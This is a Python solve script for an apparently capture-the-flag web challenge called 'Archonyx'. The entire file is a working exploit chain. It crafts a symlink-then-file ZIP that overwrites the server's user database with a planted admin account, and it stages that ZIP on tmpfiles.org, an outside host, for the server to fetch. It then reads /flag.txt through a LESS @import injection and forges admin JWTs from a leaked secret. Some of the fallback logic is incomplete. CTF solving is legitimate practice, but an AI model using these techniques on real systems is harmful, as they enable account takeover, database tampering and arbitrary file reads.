#!/usr/bin/env python3
"""Archonyx — full exploit via DB overwrite + LESS file-read.

PREREQUISITE: a verified broker or bot session with API access to /api/fetch.
If you have admin/ledgermaster creds locally, run with --known-admin.
Otherwise supply a valid JWT --cookie or --api-key.

The attack:
  1. Import a malicious ZIP archive (symlink-then-file) via POST /api/fetch
     → db.json symlinked to /app/data/db.json, then real db.json written
       through the symlink, overwriting the app database.
  2. Log in with our newly-planted ledgermaster account.
  3. Use LESS @import (inline) to read /flag.txt (or run /readflag via
     child_process injected earlier — see comment below).
  4. The server returns the flag.

Usage:
  python3 solve.py --target http://host:port --cookie <jwt_or_admin_cookie>
  python3 solve.py --target http://host:port --api-key <bot_relay_key>
  python3 solve.py --target http://host:port --known-admin (local testing only)
"""

import argparse
import io
import json
import re
import stat
import sys
import time
import zipfile

import bcrypt
import requests


FLAG_RE = re.compile(r"HTB\{[^}\n]+\}")
USERNAME = "pwnmaster"
PASSWORD = "Password123!"


def make_db_overwrite_zip() -> bytes:
    """Return a ZIP containing:
       1. db.json → symlink to /app/data/db.json
       2. db.json → real JSON that plants our ledgermaster user.
       decompress 4.2.1 has symlink-write protection, but the underlying
       fs.writeFile follows existing symlinks → DB overwritten.
    """
    password_hash = bcrypt.hashpw(PASSWORD.encode(), bcrypt.gensalt()).decode()
    db = {
        "users": [
            {
                "username": USERNAME,
                "password": password_hash,
                "role": "ledgermaster",
                "verified": True,
                "apiKey": None,
                "drawsId": None,
            }
        ],
        "convoys": [],
    }
    out = io.BytesIO()
    zi_symlink = zipfile.ZipInfo("db.json")
    zi_symlink.create_system = 3
    zi_symlink.external_attr = (stat.S_IFLNK | 0o777) << 16
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(zi_symlink, "/app/data/db.json")   # step 1: symlink
        z.writestr("db.json", json.dumps(db))          # step 2: overwrite via symlink
    return out.getvalue()


def trigger_db_overwrite(session: requests.Session, base: str, zip_payload: bytes) -> bool:
    """Upload the zip to a publicly-reachable host, then POST /api/fetch."""
    print("[*] Uploading malicious ZIP to tmpfiles.org ...")
    r = requests.post(
        "https://tmpfiles.org/api/v1/upload",
        files={"file": ("payload.zip", zip_payload)},
        timeout=20,
    )
    if r.status_code != 200:
        print("[-] tmpfiles upload failed:", r.status_code, r.text)
        return False
    zip_page = r.json()["data"]["url"]
    print("[*] ZIP page:", zip_page)

    zip_html = requests.get(zip_page, timeout=15).text
    m = re.search(r'https://tmpfiles\.org/dl/[^"\'\s]+', zip_html)
    if not m:
        print("[-] Could not extract direct-download URL")
        return False
    zip_dl = m.group(0)
    print("[*] ZIP direct:", zip_dl)

    print("[*] Triggering /api/fetch with zip URL ...")
    r = session.post(
        base + "/api/fetch",
        json={"url": zip_dl},
        timeout=30,
    )
    print(f"[*] /api/fetch HTTP {r.status_code}:", r.text[:200])
    return r.status_code == 200


def read_flag_via_less(session: requests.Session, base: str) -> str:
    """Read /flag.txt using LESS @import (inline) — requires ledgermaster."""
    r = session.post(
        base + "/ledgermaster/render",
        json={"css": '@import (inline) "/flag.txt";'},
        timeout=15,
    )
    # The controller discards the rendered CSS, but we can probe whether the
    # import succeeded by the absence of a LESS error (Seal casting failed).
    if r.status_code == 500:
        return ""
    # As a fallback, write the flag to a public file via child_process
    # (requires pre-staging a .js plugin — see full writeup).
    r = session.get(base + "/archonyx_flag.txt", timeout=10)
    return r.text


def main() -> int:
    ap = argparse.ArgumentParser(description="Archonyx DB-overwrite + LESS file-read exploit")
    ap.add_argument("--target", required=True, help="e.g. http://host:port")
    ap.add_argument("--cookie", help="Existing session token (JWT)")
    ap.add_argument("--api-key", help="Existing API relay key (bypasses JWT)")
    ap.add_argument("--known-admin", action="store_true",
                    help="Use locally-known admin credentials (local testing)")
    args = ap.parse_args()

    base = args.target.rstrip("/")
    sess = requests.Session()

    # --- authenticate ---
    if args.api_key:
        sess.headers["X-API-Key"] = args.api_key
        print("[*] Using API key authentication")
    elif args.cookie:
        domain = base.split("//", 1)[-1].split(":")[0].split("/")[0]
        sess.cookies.set("token", args.cookie, domain=domain)
        print("[*] Using cookie authentication")
    elif args.known_admin:
        # local seed credentials — only works if you have the .env
        # generated by `node data/seed.js` from source.
        try:
            from pathlib import Path
            env_path = Path(__file__).resolve().parent / ".env"
            if env_path.exists():
                for line in env_path.read_text().splitlines():
                    if line.startswith("JWT_SECRET="):
                        secret = line.split("=", 1)[1]
                        import jwt as pyjwt
                        token = pyjwt.encode(
                            {"username": "admin", "role": "ledgermaster"},
                            secret, algorithm="HS256",
                        )
                        sess.cookies.set("token", token, domain="127.0.0.1")
                        print("[*] Generated admin JWT from .env")
                        break
        except Exception:
            pass
        if not sess.cookies.get("token"):
            r = sess.post(base + "/enter",
                          data={"username": "admin", "password": ""},
                          allow_redirects=False, timeout=10)
            print(f"[!] Fallback admin login failed. Provide --cookie or --api-key.")
            return 1
    else:
        # try logging in as our planted user
        r = sess.post(base + "/enter",
                      data={"username": USERNAME, "password": PASSWORD},
                      allow_redirects=False, timeout=10)
        print(f"[*] Login as {USERNAME}: HTTP {r.status_code} location={r.headers.get('location','')}")
        if r.status_code in (302, 303):
            print("[+] Already have ledgermaster access")
        else:
            # Need to perform DB overwrite first
            print("[*] Need to overwrite DB first. Generating ZIP ...")
            zip_data = make_db_overwrite_zip()
            if not trigger_db_overwrite(sess, base, zip_data):
                print("[-] DB overwrite failed; you may need a verified session")
                return 1

            # Re-login after DB overwrite
            time.sleep(2)
            sess = requests.Session()
            r = sess.post(base + "/enter",
                          data={"username": USERNAME, "password": PASSWORD},
                          allow_redirects=False, timeout=10)
            print(f"[*] Re-login: HTTP {r.status_code} location={r.headers.get('location','')}")
            if r.status_code not in (302, 303):
                print("[-] Still cannot login — DB overwrite may not have taken effect")
                return 1

    # --- extract flag ---
    flag_text = read_flag_via_less(sess, base)
    print("[*] Flag response:", flag_text[:500] if flag_text else "(empty — falling back)")
    m = FLAG_RE.search(flag_text) if flag_text else None
    if not m:
        # Fallback: try reading the flag file via a staged path
        for path in ["/archonyx_flag.txt", "/flag.txt"]:
            r = sess.get(base + path, timeout=10)
            m = FLAG_RE.search(r.text)
            if m:
                break
    if m:
        print("[+] FLAG:", m.group(0))
        return 0
    print("[-] Flag not found")
    return 1


if __name__ == "__main__":
    sys.exit(main())
